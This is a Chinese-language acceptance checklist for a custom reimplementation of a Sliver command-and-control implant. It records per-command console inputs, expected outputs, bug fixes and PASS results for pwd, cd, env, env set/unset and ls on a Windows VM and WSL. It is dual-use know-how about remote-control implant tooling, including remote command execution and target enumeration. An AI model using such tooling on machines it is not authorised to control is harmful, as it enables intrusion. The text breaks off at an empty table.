# 104 · 命令验收单（逐条累积）

> 格式（每条命令一张，固定 7 段）：
> ① 会话与前置 ② 技术对照（RPC 字段）③ **命令与参数（可直接复制）** ④ **验收对照表（含逐字期望输出 + 实测回填）**
> ⑤ 反例与错误文本 ⑥ 不通过时的定位 ⑦ 判定（PASS/FAIL）
>
> 通用约定：
> - 「控制台输入」列原样复制，尖括号 `<>` 是占位符；
> - 「期望输出」是**逐字或格式级**的对照，能逐字就逐字；
> - 「实测」列由你回填：`= 期望` 或贴上你看到的原文。
> - **命令名与参数顺序必须真实存在**：写单子前先在 `client/command/**` 的 cobra 定义里核对 `Use:`、
>   `AddCommand` **和每个位置参数的顺序**（`chmod <path> <mode>`、`head --lines N`、`env set K V` 都是踩过的坑）。2026-12-11 的教训：`setenv`/`unsetenv` 在官方控制台里其实是 `env set` / `env unset`
>   两个子命令，写成顶层命令会直接 `unknown command`。

---

## 1. `pwd`（MSG 12 → 13，双端）

### ① 会话与前置

| 端 | 前置（在靶机上执行，记录期望值） |
|---|---|
| Windows（管理员 Dokey） | `cmd.exe` → `cd /d C:\Users\Dokey\Desktop` → 记下 `cd` 打印的路径 → 在该目录运行植入体 |
| Linux（WSL） | `cd /home/dokey` → `pwd` 记下路径 → 在该目录运行植入体 |

控制台侧：`sessions` 找到该会话 → `use <会话ID>`。

### ② 技术对照（给你 review 用）

| 项 | 官方 | 我方 |
|---|---|---|
| 请求 | `PwdReq{Request=9}`（无参数字段） | 同 |
| 响应 | `Pwd{Path=1, Response=9}` | 同 |
| 路径来源 | `os.Getwd()` | `GetCurrentDirectoryA` / `getcwd` |
| 控制台显示 | `PrintInfof("%s\n", pwd.Path)`，**只打印路径** | 同（同一个客户端） |
| 失败 | `Response.Err` 非空，控制台 `PrintErrorf` | 同 |

### ③ 命令与参数

| # | 控制台输入（原样复制） | 参数说明 |
|---|---|---|
| 1 | `sessions` | 无参 |
| 2 | `use <会话ID>` | `<会话ID>` 取自第 1 条 |
| 3 | `pwd` | 无参；返回绝对路径 |
| 4 | `cd C:\Windows` | 单参数，绝对路径 |
| 5 | `pwd` | 无参 |
| 6 | `cd "C:\Program Files"` | 单参数，**含空格必须加双引号** |
| 7 | `cd C:\NoSuchDir_w33` | 单参数，不存在的目录（反例） |
| 8 | `pwd` | 无参，验证第 7 条未改变 cwd |

Linux 端把 4/6/7 换成：`cd /etc`、`cd "/etc/ssl/certs"`、`cd /no-such-dir-w33`。

### ④ 验收对照表（Windows）

| # | 控制台输入 | 期望输出（逐字/格式） | 判定标准 | 实测（回填） |
|---|---|---|---|---|
| 1 | `sessions` | 表格中出现该会话，列含 `ID` `Hostname` `Username` `Transport`；`Username` 为 `Dokey` 或 `NT AUTHORITY\SYSTEM` 视启动身份 | 会话存在且 Hostname 与 VM 主机名一致 | |
| 2 | `use <会话ID>` | 提示已选中该会话（`Active session ...`） | 后续命令作用于该会话 | |
| 3 | `pwd` | `C:\Users\Dokey\Desktop` | **与前置记录的启动目录逐字相等**；必须是绝对路径，分隔符 `\` | |
| 4 | `cd C:\Windows` | `C:\Windows` | 输出等于新 cwd（官方 `cd` 打印新路径，不是 `Changed to`） | |
| 5 | `pwd` | `C:\Windows` | 与第 4 条一致 | |
| 6 | `cd "C:\Program Files"` | `C:\Program Files` | 空格路径可解析、不被截断 | |
| 7 | `cd C:\NoSuchDir_w33` | 错误行：`chdir C:\NoSuchDir_w33: <系统原因>`；英文系统为 `The system cannot find the file specified.`，中文系统为 `系统找不到指定的文件。` | 含路径 + 原因；**不得**把路径当成功输出 | |
| 8 | `pwd` | `C:\Program Files` | 失败 `cd` 未改变 cwd | |

### ⑤ 反例与错误文本

| 场景 | 期望 | 不允许出现 |
|---|---|---|
| `cd` 到不存在的目录 | `chdir <路径>: <系统原因>` | 空输出、只返回旧路径、`cwd:` 前缀或不含路径的错误 |
| `cd` 到文件（如 `cd C:\Windows\win.ini`） | 同上形式的错误（系统原因：不是目录 / 参数错误） | 静默成功 |
| `cd` 不给参数 | 控制台按 `"."` 处理（官方默认 `filePath="."`），输出当前路径 | 报错 |

### ⑥ 不通过时的定位

| 现象 | 先查什么 |
|---|---|
| 输出为空 | 响应是否带 `Response.Err`；植入体日志 `rpc: cd/pwd ...` 行 |
| 返回相对路径或 `.\` | 平台层 `getcwd` 调用失败后回退成请求路径（`cd` 里的兜底分支） |
| 中文/乱码或路径被截断 | 控制台编码；`Pwd.Path` 长度 >1024 时的截断 |
| `context deadline exceeded` | 传输层，不是本命令 |

### ⑦ 判定

- 全部 8 条满足 → `pwd: PASS`
- 任一条不符 → `pwd: FAIL <条号> <你看到的原文>`

### ⑧ 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员 Dokey） | **PASS** | `pwd` → `C:\Users\Dokey\Desktop`；`cd C:\\Windows` → `C:\Windows`；`cd "C:\Program Files"` → `C:\Program Files`；`cd "C:\NoSuchDir_w33"` → `rpc error ... chdir C:\NoSuchDir_w33: 系统找不到指定的文件。`；随后 `pwd` 仍为 `C:\Program Files` |
| Linux（WSL） | **PASS** | `pwd` → `/home/dokey/sliver-implants`；`cd /etc` → `/etc`；`cd "/etc/ssl/certs"` → `/etc/ssl/certs`；`cd "/no-such-dir-w33"` → `chdir /no-such-dir-w33: No such file or directory`；随后 `pwd` 仍为 `/etc/ssl/certs` |

记法：两条反例都带**路径 + 系统原因**，失败的 `cd` 未改变 cwd；与官方 `os.Chdir` 的 `chdir <path>: <reason>` 文案一致。

---

## 2. `cd`（MSG 11 → 13，双端）

### ① 会话与前置

同 `pwd`：先记录靶机上的启动目录（Windows `C:\Users\Dokey\Desktop`，Linux `/home/dokey`），并进入一个有
active session 的控制台（`sessions` → `use <ID>`）。

### ② 技术对照（review 用）

| 项 | 官方 | 我方（本次改动后） |
|---|---|---|
| 请求/响应 | `CdReq{Path=1}` → `Pwd{Path=1}`（响应类型是 Pwd，不是 Cd） | 同 |
| 无参数 | 控制台把 `"."` 作为 Path 发下去 | 同（控制台侧行为） |
| 成功 | 打印新的 cwd（`PrintPwd`） | 同 |
| 失败 | `Response.Err` = Go 的 `os.Chdir` 错误：`chdir <完整路径>: <系统原因>` | `chdir <完整路径>: <系统原因>`（**本次修掉路径被截断**） |
| 失败后 | 进程 cwd 不变 | 同 |

**本次差异与改动（1 处）**：错误信息原来用 256 字节缓冲 + `%.*s` 只取 1/3，路径超过约 85 字节就被截断；
改为 1280 字节缓冲、路径完整输出。harness 新增 106 字节路径的断言（`P2 CD ok ... 106-byte path reported whole`）。

### ③ 命令与参数

| # | 控制台输入（原样复制） | 参数说明 |
|---|---|---|
| 1 | `cd` | 无参：控制台按 `"."` 处理，应返回当前路径 |
| 2 | `cd C:\Windows` | 单参数绝对路径 |
| 3 | `cd ..` | 单参数相对路径（上一级） |
| 4 | `cd "C:\Program Files"` | 含空格，双引号 |
| 5 | `cd C:\Windows\win.ini` | 指向**文件**（反例） |
| 6 | `cd "C:\Users\Dokey\aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\bbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\tail-marker-w33"` | 约 150 字节的深路径（反例，验证路径不被截断） |
| 7 | `pwd` | 确认第 5/6 条没有改变 cwd |

Linux 对应：`cd` / `cd /etc` / `cd ..` / `cd "/etc/ssl/certs"` / `cd /etc/hostname`（文件） /
`cd "/home/dokey/aaaaaaaa…/tail-marker-w33"` / `pwd`。

### ④ 验收对照表（Windows）

| # | 控制台输入 | 期望输出（逐字/格式） | 判定标准 | 实测（回填） |
|---|---|---|---|---|
| 1 | `cd` | 当前路径（如 `C:\Users\Dokey\Desktop`） | 不报错 | |
| 2 | `cd C:\Windows` | `C:\Windows` | 与参数一致 | |
| 3 | `cd ..` | `C:\` | 上一级 | |
| 4 | `cd "C:\Program Files"` | `C:\Program Files` | 空格路径完整 | |
| 5 | `cd C:\Windows\win.ini` | `chdir C:\Windows\win.ini: <系统原因>` | 有错误且含完整路径；**不得**静默成功 | |
| 6 | 第 6 条长路径 | `chdir <完整长路径>: <系统原因>` | 错误里能读到 `tail-marker-w33`（**证明没截断**） | |
| 7 | `pwd` | `C:\Program Files` | 5/6 条未改变 cwd | |

### ⑤ 反例与错误文本（不允许出现）

| 场景 | 不允许 |
|---|---|
| `cd` 到文件 | 成功、无输出、返回旧路径 |
| `cd` 长路径失败 | 错误里的路径被截断（旧缺陷）、或只有 `failed` 没有原因 |
| `cd` 不存在目录 | 错误里没有路径 |

### ⑥ 不通过时的定位

| 现象 | 先查什么 |
|---|---|
| 错误里路径被截断 | `sliver_rpc_handle_cd` 的 err 缓冲与格式（本次已修，若复现说明跑的是旧二进制） |
| 成功后 `pwd` 与 `cd` 输出不一致 | 平台层 `getcwd` 与 `chdir` 的配对（`cd` 里的兜底分支） |
| `cd ..` 在盘符根上行为异常 | Windows 卷根语义（`C:\` 的上一级仍是 `C:\`） |

### ⑦ 判定

- 7 条全满足 → `cd: PASS`；否则 `cd: FAIL <条号> <原文>`。

### ⑧ 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员） | **PASS** | `cd` → `C:\Users\Dokey\Desktop`；`cd C:\\Windows` → `C:\Windows`；`cd ..` → `C:\`；`cd "C:\Program Files"` → `C:\Program Files`；`cd C:\\Windows\\win.ini` → `chdir C:\Windows\win.ini: 目录名称无效。`；150+ 字节长路径 → 错误里路径**完整**到 `tail-marker-w33`；随后 `pwd` 仍为 `C:\Program Files` |
| Linux（WSL） | **PASS** | `cd` → `/home/dokey/sliver-implants`；`cd /etc` → `/etc`；`cd ..` → `/`；`cd "/etc/ssl/certs"` → `/etc/ssl/certs`；`cd "/etc/hostname"` → `chdir /etc/hostname: Not a directory`；随后 `pwd` 仍为 `/etc/ssl/certs` |

一点记录：Linux 那条"长路径"实际粘成了短路径（`home/dokey/aaa./tail-marker-w33`），所以 Linux 的**超长路径**
没有被真正覆盖；截断修复在共享 handler 里，Windows 的 150+ 字节已经证明。要严格的话可在 Linux 再跑一次长路径。

---

## 3. `env`（MSG 66 → 67，双端）

### ① 会话与前置

进入一个有 active session 的控制台（`sessions` → `use <ID>`）。两端各准备一个**已知存在**的变量用于对照：
Windows 用 `USERNAME`（值 `Dokey`）与 `COMPUTERNAME`；Linux 用 `USER`（值 `dokey`）与 `HOME`。

### ② 技术对照（review 用）

| 项 | 官方（`getEnvHandler`） | 我方（本次改动后） |
|---|---|---|
| `Name` 为空 | 返回**全部**环境变量（`os.Environ()`），一项一行 `KEY=VALUE` | 同 |
| `Name` 非空 | 返回**恰好一项**：`Key = 请求里写的名字`、`Value = os.Getenv(Name)` | 同（**本次修掉两点**：原来查不到就返回 0 项；原来 Key 用环境里的原始大小写） |
| 查不到该变量 | 返回一项，值为空 → 控制台打印 `NAME=` | 同（原来什么都不打印） |
| 大小写 | Windows 的 `os.Getenv` 走系统查找，**大小写不敏感**；POSIX 敏感 | 同（新增 `sliver_env_key_equal`：Win32 `_stricmp`，POSIX `strcmp`） |
| 控制台渲染 | `PrintGetEnvInfo`：`Printf("%s=%s\n", Key, Value)` | 同 |

### ③ 命令与参数

| # | 控制台输入（原样复制） | 参数说明 |
|---|---|---|
| 1 | `env` | 无参：列出全部变量 |
| 2 | `env PATH` | 变量名作为唯一参数，大小写按系统习惯 |
| 3 | `env username`（Windows） | 小写形式，验证大小写不敏感 |
| 4 | `env SLIVER_W33_UNSET` | 一个**从未设置**的变量名（反例） |
| 5 | `env "NAME WITH SPACE"` | 带空格的变量名（反例：不存在名） |

Linux 对应：`env` / `env PATH` / `env user`（小写，**应查不到**，POSIX 大小写敏感）/ `env SLIVER_W33_UNSET`。

### ④ 验收对照表（Windows）

| # | 控制台输入 | 期望输出（逐字/格式） | 判定标准 | 实测（回填） |
|---|---|---|---|---|
| 1 | `env` | 每个变量一行 `KEY=VALUE`；能找到 `USERNAME=Dokey`、`COMPUTERNAME=<VM名>`、`PATH=...` | 行数 > 30 且上述键存在 | |
| 2 | `env PATH` | **只有一行** `PATH=<完整值>` | 与靶机 `echo %PATH%` 的值一致 | |
| 3 | `env username` | **只有一行** `username=Dokey`（键回显你输入的小写） | 值等于第 1 条里的 `USERNAME` | |
| 4 | `env SLIVER_W33_UNSET` | **只有一行** `SLIVER_W33_UNSET=` | 有这一行、值为空；**不能**什么都不打印 | |
| 5 | `env "NAME WITH SPACE"` | 一行 `NAME WITH SPACE=` | 不报错、不崩溃 | |

Linux 侧：`env` 有 `USER=dokey`、`HOME=/home/dokey`；`env PATH` 一行且与 `echo $PATH` 一致；
`env user` → 一行 `user=`（空值，**不能**返回 `USER=dokey`）；`env SLIVER_W33_UNSET` → 一行空值。

### ⑤ 反例与错误文本

| 场景 | 不允许 |
|---|---|
| 查不存在的变量 | 无输出、报错、或返回全部变量 |
| 小写名（Windows） | 返回空值（应为大小写不敏感命中） |
| 小写名（Linux） | 命中 `USER`（POSIX 区分大小写） |
| `env PATH` | 返回多行（说明 Name 过滤失效） |

### ⑥ 不通过时的定位

| 现象 | 先查什么 |
|---|---|
| `env PATH` 多行 | `sliver_rpc_handle_env` 的 Name 解析（field 1） |
| 查不到时无输出 | 本次修复是否在跑的二进制里（`generate` 后要重新下发） |
| 小写名查不到 | `sliver_env_key_equal`（Win32 `_stricmp`）与平台层是否重编 |
| 值被截断 | `sliver_env_t.value` 只有 4096 字节（已与官方一致，官方也是定长） |

### ⑦ 判定

- 5 条全满足 → `env: PASS`；否则 `env: FAIL <条号> <原文>`。

### ⑧ 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员） | **PASS** | `env` 列出 47 个变量（含 `USERNAME=Dokey`、`COMPUTERNAME=DESKTOP-MD1B0D6`）；`env PATH` 单行且与系统一致；`env username` → `username=Dokey`（**大小写不敏感命中 + 键回显小写**）；`env SLIVER_W33_UNSET` → `SLIVER_W33_UNSET=`；`env "NAME WITH SPACE"` → `NAME WITH SPACE=` |
| Linux（WSL） | **PASS** | `env` 列出全部变量（含 `USER=dokey`、`HOME=/home/dokey`）；`env PATH` 单行；**`env user` → `user=`（POSIX 区分大小写，未命中 `USER`）**；`env SLIVER_W33_UNSET` → `SLIVER_W33_UNSET=` |

---

## 4. `env set`（MSG 68 → 69，双端）

### ① 会话与前置

`use <ID>`。准备一个**唯一名字**避免和系统变量撞车：`SLIVER_T1`（下文都用它）。

### ② 技术对照（review 用）

| 项 | 官方（`setEnvHandler`） | 我方（本次改动后） |
|---|---|---|
| 请求 | `SetEnvReq{Variable: EnvVar{Key=1, Value=2}}` | 同 |
| 语义 | `os.Setenv(Key, Value)`：覆盖同名；空值在 Windows 上等于删除 | 同（`SetEnvironmentVariableA` / `setenv(...,1)`） |
| 子进程可见 | 是（进程环境被改） | 同 |
| 上限 | Windows 单值 32767 字符；Go 无额外限制 | **同**（原来值缓冲 4096，超过就报"missing variable"；环境列表值缓冲也是 4096，长值回读为空——本次一并修掉） |
| 控制台输出 | `Set <name> to <value>` | 同 |
| 失败 | `Response.Err` 带系统原因 | `setenv <key>: cannot set the variable (win32/errno N)` |

**本次改动**：① 值上限 4096 → 32768（堆分配），键 512 → 1024；② 环境列表改为堆字符串（原来定长
4096 会把长值读成空）；③ 解析失败不再伪装成 "missing variable"，而是说明字段与上限；④ 失败带平台错误码。

**控制台语法（2026-12-11 更正）**：官方把 set/unset 做成 `env` 的**子命令**，不是顶层命令——
`env set <KEY> <VALUE>`、`env unset <NAME>`。本单早期版本写成 `setenv`/`unsetenv`，在真实控制台会报
`unknown command`，已更正。

### ③ 命令与参数

| # | 控制台输入（原样复制） | 参数说明 |
|---|---|---|
| 1 | `env set SLIVER_T1 v1` | 子命令 set + 键 + 值 |
| 2 | `env SLIVER_T1` | 回读 |
| 3 | `execute -o cmd /c echo %SLIVER_T1%`（Linux：`execute -o sh -c 'echo $SLIVER_T1'`） | 子进程可见性 |
| 4 | `env set SLIVER_T1 v2` | 覆盖同名 |
| 5 | `env set SLIVER_T2 <5000 个 a>` | **长值**（>4096，验证本次修复） |
| 6 | `env SLIVER_T2` | 回读长度 |
| 7 | `env set SLIVER_T3 "hello world"` | 带空格的值（引号） |

### ④ 验收对照表（Windows）

| # | 控制台输入 | 期望输出 | 判定标准 | 实测（回填） |
|---|---|---|---|---|
| 1 | `env set SLIVER_T1 v1` | `Set SLIVER_T1 to v1` | 无 rpc error | |
| 2 | `env SLIVER_T1` | `SLIVER_T1=v1` | 值一致 | |
| 3 | `execute -o cmd /c echo %SLIVER_T1%` | 子进程输出 `v1` | 子进程继承 | |
| 4 | `env set SLIVER_T1 v2` → `env SLIVER_T1` | `SLIVER_T1=v2` | 覆盖而非追加 | |
| 5 | `env set SLIVER_T2 <5000 a>` | `Set SLIVER_T2 to aaa…` | **不报 malformed/missing** | |
| 6 | `env SLIVER_T2` | 一行，值长度 **5000** | 长度一致（不是空、不是 4096） | |
| 7 | `env set SLIVER_T3 "hello world"` → `env SLIVER_T3` | `SLIVER_T3=hello world` | 空格保留 | |

Linux 侧：同 1–7（第 3 条用 `sh -c 'echo $SLIVER_T1'`；POSIX 上 `setenv` 对空值是"设为空"而不是删除，
验收时只看 `env` 回读为空值即可）。

### ⑤ 反例与错误文本

| 场景 | 期望 |
|---|---|
| `env set` 少参数（`env set ONLYKEY`） | 控制台按 cobra 规则报参数个数错误（`accepts 2 arg(s), received 1`），不下发 |
| 直接发一个字段错乱的请求（工具/脚本） | `setenv: malformed request (needs EnvVar{Key, Value}; key < 1024 bytes, value < 32768 bytes)` |
| 键含 `=`（如 `env set "A=B" v`） | 报错并带平台错误码，不能静默成功 |

### ⑥ 不通过时的定位

| 现象 | 先查什么 |
|---|---|
| 第 6 条回读为空 | 跑的是不是旧二进制（4096 上限的版本）；`sliver_env_list` 的堆字符串是否生效 |
| 子进程看不到（第 3 条） | `execute` 是否继承了环境（`EnvInheritance` 字段） |
| 覆盖变成追加 | `SetEnvironmentVariableA` 的第 3 个参数语义（应为覆盖） |

### ⑦ 判定

- 7 条全满足 → `env set: PASS`；否则 `env set: FAIL <条号> <原文>`。

### ⑧ 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员） | **PASS** | `env set SLIVER_T1 v1` → `Set SLIVER_T1 to v1`；`env SLIVER_T1` → `v1`；`execute -o cmd /c echo %SLIVER_T1%` → `v1`（子进程继承）；覆盖为 `v2`；**5000 字节值设置成功且回读整串**；`hello world` 空格保留 |
| Linux（WSL） | **PASS（含一条待查）** | 1、2、4、5、6、7 全部通过（长值同样整串回读）；第 3 条 `execute -o sh -c 'echo $SLIVER_T1'` 报 `implant timeout`——**原因不在 `env set`**，见下 |

**关于第 3 条（Linux）**：控制台打出 `Execute: sh []`，参数是**空的**。官方 `execute` 命令设置了
`ParseErrorsWhitelist.UnknownFlags = true`（`client/command/exec/commands.go:45`），所以 `-c` 及其值被当作
未知 flag 静默吞掉，植入体收到的是"无参数启动 `sh`"。`sh` 无参数会读 stdin，而植入体的子进程 stdin 是
一根一直开着的管道 → 子进程阻塞 → 60 s 后客户端与植入体的截止时间同时到点（客户端 `DefaultTimeout=60`，
植入体内部 `deadline=60s`），于是报 `DeadlineExceeded`。

**正确写法**：`execute -o sh -- -c 'echo $SLIVER_T1'`（`--` 之后的全部按位置参数下发）。这条属于
`execute` 命令自己的验收范围，已记入 `103` 的 execute 行；`env set` 判定不受影响。

`env set` 的实现（值上限、堆化环境列表、错误文本）已按本单自测证据通过，等本次 PASS 后合入。

---

## 5. `env unset`（MSG 85 → 85，双端）

### ① 会话与前置

`use <ID>`。用唯一名字避免撞系统变量：`SLIVER_U1`。

### ② 技术对照（review 用）

| 项 | 官方（`unsetEnvHandler`） | 我方（本次改动后） |
|---|---|---|
| 请求/响应 | `UnsetEnvReq{Name=1}` → `UnsetEnv{Response=9}` | 同 |
| 语义 | `os.Unsetenv(Name)`：删除；**名字本来不存在也算成功**（no-op） | 同（Win32 `SetEnvironmentVariable(name, NULL)` / POSIX `unsetenv`） |
| 大小写 | 由 OS 决定：Windows 不敏感，POSIX 敏感 | 同 |
| 控制台输出 | `Successfully unset <name>` | 同 |
| 空/缺 Name | Go 侧系统错误 | `unsetenv: malformed request (needs Name=1, non-empty, < 1024 bytes)` |
| 失败原因 | 系统错误原文 | `unsetenv <name>: cannot unset the variable (win32/errno N)` |

**本次改动**：① 失败带平台错误码；② 解析失败不再只说 "missing variable name"，而是点名字段与上限；
③ 尺寸与 `env set` 统一（Name < 1024）。

### ③ 命令与参数

| # | 控制台输入（原样复制） | 参数说明 |
|---|---|---|
| 1 | `env set SLIVER_U1 hello` | 先造一个变量 |
| 2 | `env unset SLIVER_U1` | 子命令 unset + 名字（1 个参数） |
| 3 | `env SLIVER_U1` | 回读：应为空值行 |
| 4 | `execute -o cmd /c echo [%SLIVER_U1%]`（Linux：`execute -o sh -- -c 'echo [$SLIVER_U1]'`） | 子进程看不到 |
| 5 | `env unset SLIVER_U1` | 再删一次（不存在的 no-op） |
| 6 | `env unset SLIVER_NEVER_SET_W33` | 从未设置过的名字（反例） |
| 7 | `env set Sliver_U2 x` → `env unset sliver_u2` → `env Sliver_U2` | Windows 大小写不敏感 |

Linux 第 7 条改成：`env set SLIVER_U3 x` → `env unset sliver_u3` → `env SLIVER_U3`（POSIX **区分大小写**，
所以变量仍在）。

### ④ 验收对照表（Windows）

| # | 控制台输入 | 期望输出 | 判定标准 | 实测（回填） |
|---|---|---|---|---|
| 1 | `env set SLIVER_U1 hello` | `Set SLIVER_U1 to hello` | — | |
| 2 | `env unset SLIVER_U1` | `Successfully unset SLIVER_U1` | 无 rpc error | |
| 3 | `env SLIVER_U1` | `SLIVER_U1=`（空值） | 值为空 | |
| 4 | `execute -o cmd /c echo [%SLIVER_U1%]` | `[%SLIVER_U1%]`（cmd 对**未定义**变量保留字面量，不像 bash 展开成空串） | 子进程没有该变量 | |
| 5 | `env unset SLIVER_U1` | `Successfully unset SLIVER_U1` | **不报错**（不存在也算成功） | |
| 6 | `env unset SLIVER_NEVER_SET_W33` | `Successfully unset SLIVER_NEVER_SET_W33` | 不报错 | |
| 7 | `env set Sliver_U2 x` → `env unset sliver_u2` → `env Sliver_U2` | 最后一行 `Sliver_U2=` | Windows 不敏感，已被删掉 | |

Linux 对照：第 4 条 → `[]`（bash 把未定义变量展开成空串，与 cmd 行为不同，两者都对）；**第 7 条** `env unset sliver_u3` 之后 `env SLIVER_U3` 仍是 `SLIVER_U3=x`
（POSIX 敏感，小写名是另一个变量）——这是**平台差异的正确行为**，不是 bug。

### ⑤ 反例与错误文本

| 场景 | 期望 |
|---|---|
| 删一个不存在的名字 | 成功（no-op），`Successfully unset …` |
| 工具直接发空 payload | `unsetenv: malformed request (needs Name=1, non-empty, < 1024 bytes)` |
| `env unset` 不带参数 | 控制台 cobra 报参数个数错误，不下发 |

### ⑥ 不通过时的定位

| 现象 | 先查什么 |
|---|---|
| 第 3 条仍显示旧值 | 跑的是不是新二进制；`sliver_env_unset` 的返回值是否被吞 |
| 第 4 条子进程仍看到变量 | `execute` 是否继承环境（Windows 上 `SetEnvironmentVariable` 是进程级的） |
| 第 7 条 Linux 变量消失 | 说明用成了 `_stricmp` 一类逻辑（POSIX 必须区分大小写） |

### ⑦ 判定

- Windows 7 条 + Linux 7 条（第 7 条按平台差异判定）全满足 → `env unset: PASS`；
  否则 `env unset: FAIL <条号> <原文>`。

### ⑧ 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员） | **PASS** | `env set SLIVER_U1 hello` → `Successfully unset SLIVER_U1` → `env SLIVER_U1` 空值；`execute -o cmd /c echo [%SLIVER_U1%]` → `[%SLIVER_U1%]`（未定义变量保留字面量）；重复删除、从未设置的名字都成功；`Sliver_U2` 用小写 `sliver_u2` 删除后为空（不敏感） |
| Linux（WSL） | **PASS** | 同上；`execute -o sh -- -c 'echo [$SLIVER_U1]'` → `[]`；**`SLIVER_U3` 用小写 `sliver_u3` 删除后仍是 `SLIVER_U3=x`**（POSIX 敏感，符合预期） |

两点记录：① Windows 第 4 条的期望值我写错了（写成 `[]`），cmd 对未定义变量保留字面量，实际 `[%SLIVER_U1%]` 才是"子进程没有该变量"的证据，已更正；② Linux 第 4 条 `[]` 是 bash 的展开行为，两端都对。

---

## 6. `ls`（MSG 5 → 6，双端）

### ① 会话与前置

`use <ID>`。准备一个已知内容的目录：Windows 用 `C:\Users\Dokey\Desktop`，Linux 用 `/home/dokey`；
再准备一个不存在的路径用于反例。

### ② 技术对照（review 用）

| 项 | 官方（`dirListHandler`） | 我方（改前） | 现状 |
|---|---|---|---|
| `Ls.Path` / `Exists` | 回传绝对路径与存在性 | 一致 | 一致 |
| **`Timezone`(4) / `TimezoneOffset`(5)** | `time.Now().Zone()` → 名字 + 秒偏移 | **不发送** → 客户端 `time.FixedZone("", 0)`，**所有时间按 UTC 显示** | **已修**：发送本地时区名与秒偏移 |
| **`FileInfo.Uid`(7)/`Gid`(8)** | POSIX 填数字 uid/gid（Windows 不填） | 不填 → 客户端 owner 列空白 | **已修**（POSIX 填，Windows 保持空——与官方一致） |
| **列表首行 `.`** | 目录自身作为 `.` 一项 | 没有 | **已修** |
| 条目字段 Name/Size/ModTime/Mode/Link | 全填 | 一致 | 一致 |
| 控制台格式 | `<path> (N items, <size>)` + 表：`mode  owner+name  size/<dir>  <RubyDate>` | 同一个客户端，一致 | — |

**已知差异（本轮不判 PASS/FAIL，等你定）**：官方支持 **glob/过滤**（`ls /etc/*.conf`、`ls 某个文件`）——
`determineDirPathFilter` 把路径拆成目录 + 模式再过滤；我方目前只列目录，`ls <文件>` 会返回空列表。
要不要把 glob 一起做进本轮，给个话即可（估 1～2 轮）。

### ③ 命令与参数

| # | 控制台输入（原样复制） | 参数说明 |
|---|---|---|
| 1 | `ls C:\Users\Dokey\Desktop` | 单参数绝对目录 |
| 2 | `ls C:\Users\Dokey\Desktop\w33-ls.txt`（先在该目录建个文件） | 指向文件（已知差异项） |
| 3 | `ls C:\NoSuchDir_w33` | 不存在的目录（反例） |
| 4 | `ls .` | 相对路径（当前目录） |

Linux：`ls /home/dokey`、`ls /home/dokey/w33-ls.txt`、`ls /no-such-dir-w33`、`ls .`。

### ④ 验收对照表（Windows）

| # | 控制台输入 | 期望输出 | 判定标准 | 实测（回填） |
|---|---|---|---|---|
| 1 | `ls C:\Users\Dokey\Desktop` | 首行 `C:\Users\Dokey\Desktop (N items, <size>)`，下行等号；表格**第一行是 `.`**，类型列 `<dir>` | 首行 `.` 存在且为目录 | |
| 2 | 同上 | 时间列形如 `Thu Dec 11 13:05:00 **+0800** 2025` | 偏移是**本机时区**（+0800），不是 `+0000` | |
| 3 | 同上 | `w33-ls.txt` 那行的时间与靶机 `dir` 里同一文件的时间**同一分钟** | 不差时区 | |
| 4 | `ls C:\NoSuchDir_w33` | 明确错误（不存在），不是空列表 | 有错误文本 | |
| 5 | `ls .` | 与 `pwd` + `ls <该路径>` 结果一致 | 路径解析正确 | |

Linux 追加：`ls /home/dokey` 的 owner 列形如 `1000:1000`（数字），时间同样是 `+0800`。

### ⑤ 反例与不允许出现

- 时间列出现 `+0000`（说明 `TimezoneOffset` 没发）；
- 首行不是 `.`；
- Linux 上 owner 列全空（说明 `Uid/Gid` 没填）；
- `ls` 不存在的目录返回空列表且无错误。

### ⑥ 不通过时的定位

| 现象 | 先查什么 |
|---|---|
| 时间是 `+0000` | `sliver_local_timezone` 的返回值；`sliver_ls_encode` 的字段 4/5 |
| 没有 `.` 行 | `dispatch.c` 里 `sliver_fs_stat` 是否成功、`ls_collect` 是否被调用 |
| owner 空 | posix `sliver_fs_list`/`sliver_fs_stat` 是否填 uid/gid；Windows 上**应当**为空 |

### ⑦ 判定

- 1–5 全满足（Linux 加 owner 一条） → `ls: PASS`；否则 `ls: FAIL <条号> <原文>`。
- 第 2 条（文件路径/glob）与 `ls *.conf` 属于**已知差异**，单独回答要不要做。

### ⑨ 第二轮（2026-12-11，按你的决定补 glob + 修 Windows）

你在真机上跑出来的三个问题，已定位并修：

| 现象 | 根因 | 修复 |
|---|---|---|
| `ls C:\Users\Dokey\Desktop` → `rpc error: string field contains invalid UTF-8` | 列目录用的是 **ANSI** API（`FindFirstFileA`/`GetFileAttributesExA`），中文名是 GBK 字节，protobuf `string` 必须是 UTF-8 → 服务端拒收整条回复 | 全部换成 W API（`FindFirstFileW`/`GetFileAttributesExW`）+ UTF-8 转换 |
| `ls C:\Users\Dokey\Desktop` 回显成 `…\Desktop\UsersDokeyDesktop`、0 项 | 控制台把 `\` 当转义吃掉（`C:\Users` → `C:Users`），植入体收到的是盘符相对路径；我方当时既不拆"目录+模式"也不报错 | 按官方 `determineDirPathFilter` 拆成目录 + 模式：`C:UsersDokeyDesktop` → 目录 `C:` + 过滤 `UsersDokeyDesktop` → 0 项（与官方一致）；目录真不存在时回 `Response.Err` |
| 不存在的目录只回空表、无错误 | 只判断 `exists`，没有错误文本 | 目录打不开时返回 `ls <dir>: <系统原因>`（`Exists=0`） |
| glob 未支持 | — | 已做：`ls <dir>/<pattern>`（`*`/`?`），Windows 不区分大小写、POSIX 区分；`ls <文件>` 等价于父目录 + 精确名过滤；**带模式的列表不再输出 `.` 行**（与官方一致） |

**自测证据**：`P2 LS ok: 2 entries, 1 with a size, 2 with a mode; zone "中国标准时间" +28800s east of UTC; 0 owners; UTF-8 name kept; 2 matched *.txt; missing dir refused`

**补充验收项（第二轮）**：

| # | 控制台输入 | 期望输出 | 判定标准 | 实测（回填） |
|---|---|---|---|---|
